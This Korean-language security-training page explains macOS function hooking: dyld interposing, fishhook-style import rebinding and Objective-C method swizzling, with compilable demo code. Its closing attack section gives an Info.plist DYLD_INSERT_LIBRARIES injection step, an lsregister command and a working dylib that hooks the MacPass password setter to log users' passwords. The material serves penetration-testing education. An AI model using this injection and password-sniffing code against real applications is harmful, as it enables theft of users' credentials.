# <span class="translation-source-anchor" id="macos-function-hooking"></span>macOS 함수 후킹

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>함수 인터포징

**dylib**를 만들고, **`__interpose` (`__DATA___interpose`)** 섹션(또는 **`S_INTERPOSING`** 플래그가 지정된 섹션)에 **함수 포인터** 튜플을 넣어 다음을 가리키게 합니다. **원본** 함수와 **대체** 함수.

그런 다음 **주입** 전에 **`DYLD_INSERT_LIBRARIES`** 를 사용해 dylib를 주입합니다(인터포징은 메인 앱이 로드되기 전에 이루어져야 합니다). 당연히 [**제한 사항**은 **`DYLD_INSERT_LIBRARIES`** 사용에도 적용됩니다](macos-library-injection/index.html#check-restrictions).

### <span class="translation-source-anchor" id="interpose-printf"></span>printf 인터포즈하기

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> **`DYLD_PRINT_INTERPOSING`** 환경 변수를 사용하면 인터포징을 디버깅하고 인터포즈 프로세스를 출력할 수 있습니다.

또한 **인터포징은 프로세스와 로드된 라이브러리 사이에서 이루어지며**, 공유 라이브러리 캐시에서는 작동하지 않는다는 점에 유의하세요.

### <span class="translation-source-anchor" id="dynamic-interposing"></span>동적 인터포징

이제 **`dyld_dynamic_interpose`** 함수를 사용해 함수를 동적으로 인터포즈할 수도 있습니다. 이를 통해 함수 인터포징을 **런타임**에 **프로그래밍 방식으로** 수행할 수 있으며, **시작 시점**에만 수행할 필요가 없습니다.

바꿀 **함수와 대체** 함수의 **튜플**만 지정하면 됩니다.

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>임포트 테이블 리바인딩(fishhook 방식)

이미 **프로세스 내부에서** 코드를 실행할 수 있고 대상을 다시 실행하지 않은 채 **임포트된 C 함수**를 후킹하려는 경우, 매우 일반적으로 쓰이는 기본 기법은 **심볼 리바인딩** (**`fishhook`** 으로 널리 알려짐)입니다.

**`__interpose`** 섹션을 사용하는 대신, 이 기법은 Mach-O 메타데이터(`__LINKEDIT` -> 간접 심볼 테이블 -> `__la_symbol_ptr` / `__nl_symbol_ptr`)를 순회해 현재 이미지에서 사용하는 **임포트 슬롯을 덮어씁니다** . 이미 **실행 중인** 프로세스의 함수를 후킹하거나 **`rebind_symbols_image`** 를 사용해 **특정 이미지 하나만** 후킹할 때 매우 유용합니다.<sup>[[2]](#references)</sup>

> [!TIP]
> 이는 실제로 **임포트 포인터**를 거치는 호출에만 영향을 줍니다. 대상 함수가 **같은 이미지 내부에서 직접 호출**되는 경우에는 다시 쓸 임포트 슬롯이 없으므로, 이 기법으로는 해당 호출 지점을 찾을 수 없습니다.

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

최근 macOS 버전에서는 리바인딩 대상 중 상당수가 더 이상 쓰기 가능한 **`__DATA`** 페이지에 있지 않습니다. 리바인더는 보통 포인터를 패치하기 전에 **`__DATA_CONST`** 를 일시적으로 쓰기 가능하게 만들어야 합니다. 또한 Apple Silicon / **`arm64e`** 에서는 **`__AUTH_CONST.__auth_got`** 에 인증된 포인터와 추가 간접 참조가 있을 수 있으므로, 기존의 lazy/non-lazy 심볼 포인터 섹션만 검색하는 리바인더는 일부 호출 지점을 놓칠 수 있습니다.<sup>[[3]](#references)</sup>

> [!CAUTION]
> **`arm64e`** ABI는 다수의 함수 포인터에 **포인터 인증(PAC)** 을 사용합니다. Intel에서 작동하던 무분별한 포인터 쓰기가 Apple Silicon에서는 호출 지점을 망가뜨릴 수 있습니다. 직접 리바인더나 인라인 후커를 작성할 때는 **`<ptrauth.h>`** 의 헬퍼, 예를 들어 **`ptrauth_sign_unauthenticated`** 또는 **`ptrauth_auth_and_resign`** 를 사용할 준비를 하고, **`arm64e`** 대상에서 특히 테스트하세요.

**`__AUTH`**, **`__AUTH_CONST`** 및 **`__auth_got`** 에 대한 자세한 내용은 [이 페이지](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md)를 확인하세요.

## <span class="translation-source-anchor" id="method-swizzling"></span>메서드 스위즐링

Objective-C에서 메서드는 다음과 같은 방식으로 호출됩니다: **`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

**객체**, **메서드** 및 **매개변수**가 필요합니다. 메서드가 호출되면 **메시지가 전송**되며, 이때 **`objc_msgSend`** 함수가 사용됩니다: `int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

객체는 **`someObject`**, 메서드는 **`@selector(method1p1:p2:)`** 이고, 인수는 **value1**, **value2**입니다.

객체 구조를 따라가면 메서드 코드의 **이름**과 **포인터**가 **저장된** **메서드 배열**에 도달할 수 있습니다.<sup>[[1]](#references)</sup>

> [!CAUTION]
> 메서드와 클래스는 이름을 기준으로 액세스하므로 이 정보는 바이너리에 저장됩니다. 따라서 `otool -ov </path/bin>` 또는 [`class-dump </path/bin>`](https://github.com/nygard/class-dump)를 사용해 가져올 수 있습니다.

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>메서드 원시 정보에 액세스하기

다음 예시처럼 이름, 매개변수 개수 또는 주소와 같은 메서드 정보를 가져올 수 있습니다:

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>method_exchangeImplementations를 사용한 메서드 스위즐링

**`method_exchangeImplementations`** 함수는 한 함수의 **구현 주소**를 다른 함수의 것으로 **변경**할 수 있게 해줍니다. **구현**을 **다른 함수의 구현과**

> [!CAUTION]
> 따라서 함수가 호출되면 **다른 함수가 실행됩니다**.

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> 이 경우 **정상 메서드의 구현 코드**가 **메서드** **이름**을 **확인**하면, 이를 **감지**하고 실행을 막을 수 있습니다.
>
> 다음 기법에는 이러한 제한이 없습니다.

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>method_setImplementation을 사용한 메서드 스위즐링

앞서 설명한 방식은 한 메서드의 구현을 다른 메서드의 구현으로 바꾸는 것이므로 다소 이상합니다. **`method_setImplementation`** 함수를 사용하면 한 메서드의 **구현**을 **다른 메서드**의 구현으로 **변경**할 수 있습니다.

새 구현에서 원래 구현을 호출할 계획이라면 덮어쓰기 전에 **원래 구현의 주소를 저장**해야 합니다. 나중에는 그 주소를 찾기가 훨씬 더 복잡해지기 때문입니다.

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>후킹 공격 방법론

이 페이지에서는 함수를 후킹하는 다양한 방법을 다뤘습니다. 하지만 이러한 방법에는 모두 **공격 대상 프로세스 내부에서 코드를 실행하는 것**이 필요합니다.

이를 수행하는 가장 간단한 기법은 [환경 변수를 통한 Dyld 주입 또는 하이재킹](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md)입니다. 하지만 [Dylib 프로세스 주입](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port)으로도 가능할 것 같습니다.

하지만 두 가지 방법 모두 **보호되지 않은** 바이너리/프로세스에만 **제한**됩니다. 각 기법을 살펴보고 자세한 제한 사항을 확인하세요.

하지만 함수 후킹 공격은 매우 구체적인 공격입니다. 공격자는 **프로세스 내부의 민감한 정보를 훔치기 위해** 이 공격을 수행합니다(그렇지 않다면 프로세스 주입 공격을 하면 됩니다). 이러한 민감한 정보는 MacPass와 같이 사용자가 다운로드한 앱에 있을 수 있습니다.

따라서 공격자는 취약점을 찾거나 애플리케이션 서명을 제거한 다음, 애플리케이션의 Info.plist를 통해 **`DYLD_INSERT_LIBRARIES`** 환경 변수를 주입하고 다음과 같은 항목을 추가할 수 있습니다.

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

그런 다음 애플리케이션을 **다시 등록**합니다.

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

해당 라이브러리에 비밀번호, 메시지 등의 정보를 유출하는 후킹 코드를 추가합니다.

> [!CAUTION]
> 최신 버전의 macOS에서는 애플리케이션 바이너리의 **서명을 제거**했으며 해당 애플리케이션이 이전에 실행된 적이 있다면, macOS는 더 이상 애플리케이션을 **실행하지 않습니다** .

#### <span class="translation-source-anchor" id="library-example"></span>라이브러리 예시

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [메서드 스위즐링 - NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook: Mach-O 바이너리에서 심볼을 동적으로 재바인딩하는 과정을 간소화하는 라이브러리](https://github.com/facebook/fishhook)
- [3] [포인터 인증 — Clang 문서](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


